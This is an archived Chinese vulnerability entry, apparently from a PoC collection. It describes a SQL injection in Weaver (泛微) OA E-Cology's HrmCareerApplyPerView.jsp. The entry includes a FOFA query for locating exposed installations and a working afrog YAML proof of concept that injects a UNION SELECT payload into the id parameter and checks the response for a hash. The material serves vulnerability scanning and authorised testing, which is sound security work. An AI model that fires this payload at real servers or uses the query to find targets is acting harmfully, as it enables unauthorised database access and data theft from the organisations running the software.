---
title: 'e-cology-hrmcareerapplyperview-sqli: 泛微OA E-Cology HrmCareerApplyPerView.jsp SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: 泛微
product: 泛微OA E-Cology
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/e-cology-hrmcareerapplyperview-sqli.yaml
biupoc_url: https://poc.biu.life/ti/9wWSMPBIu_b1aNcfqYAyKTch7fPsQT3D4iKA-QVH2_s0gAbgKnkOT0hidEJeQDAXgpxSG8KjXeGjEY7pNY3PmC27xuyYsZXUWsmODx31_jgIq-7KTEY0kTgZPDTn6cPXwkia45yjyGtpKg5wXQ4hQIA
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E6%B3%9B%E5%BE%AEOA-E-Cology-HrmCareerApplyPerView.jsp-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17677268.html
- https://peiqi.wgpsec.org/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Cology%20HrmCareerApplyPerView.jsp%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
- https://cn-sec.com/archives/2964575.html
- https://www.ihonker.com/thread-32319-1-1.html
- https://github.com/0day404/HV-2024-POC/blob/main/%E6%B3%9B%E5%BE%AE%20HrmCareerApplyPerView%20sql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/weaver-ecology-hrmcareer-sqli.yaml
- https://bbs.decoyit.com/thread-592-1-1.html
- https://cn-sec.com/archives/1652700.html
---

# e-cology-hrmcareerapplyperview-sqli: 泛微OA E-Cology HrmCareerApplyPerView.jsp SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/9wWSMPBIu_b1aNcfqYAyKTch7fPsQT3D4iKA-QVH2_s0gAbgKnkOT0hidEJeQDAXgpxSG8KjXeGjEY7pNY3PmC27xuyYsZXUWsmODx31_jgIq-7KTEY0kTgZPDTn6cPXwkia45yjyGtpKg5wXQ4hQIA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：泛微OA E-Cology
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

泛微OA HrmCareerApplyPerView.jsp文件存在SQL注入漏洞，攻击者通过漏洞可以读取服务器敏感文件fofa: app="泛微-协同办公OA"

## PoC

```yaml
id: e-cology-hrmcareerapplyperview-sqli

info:
  name: 泛微OA E-Cology HrmCareerApplyPerView.jsp SQL注入漏洞
  author: zan8in
  severity: critical
  verified: true
  description: |-
    泛微OA HrmCareerApplyPerView.jsp文件存在SQL注入漏洞，攻击者通过漏洞可以读取服务器敏感文件
    fofa: app="泛微-协同办公OA"
  tags: e-cology,sqli
  created: 2025/06/11

set:
  randstr: randLowercase(3)
  md5str: md5(randstr)
rules:
  r0:
    request:
      method: GET
      path: /pweb/careerapply/HrmCareerApplyPerView.jsp?id=1 union select 1,2,sys.fn_sqlvarbasetostr(HashBytes('MD5','{{randstr}}')),db_name(1),5,6,7
    expression: response.status == 200 && response.body.bcontains(bytes(md5str))
expression: r0()
```

独立文件：[`pocs/2025/2025_e-cology-hrmcareerapplyperview-sqli-泛微oa-e-cology-hrmcareerapplyperview-jsp-sql注入漏洞.yaml`](../../pocs/2025/2025_e-cology-hrmcareerapplyperview-sqli-泛微oa-e-cology-hrmcareerapplyperview-jsp-sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/e-cology-hrmcareerapplyperview-sqli.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E6%B3%9B%E5%BE%AEOA-E-Cology-HrmCareerApplyPerView.jsp-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17677268.html
- https://peiqi.wgpsec.org/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Cology%20HrmCareerApplyPerView.jsp%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
- https://cn-sec.com/archives/2964575.html
- https://www.ihonker.com/thread-32319-1-1.html
- https://github.com/0day404/HV-2024-POC/blob/main/%E6%B3%9B%E5%BE%AE%20HrmCareerApplyPerView%20sql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/weaver-ecology-hrmcareer-sqli.yaml
- https://bbs.decoyit.com/thread-592-1-1.html
- https://cn-sec.com/archives/1652700.html
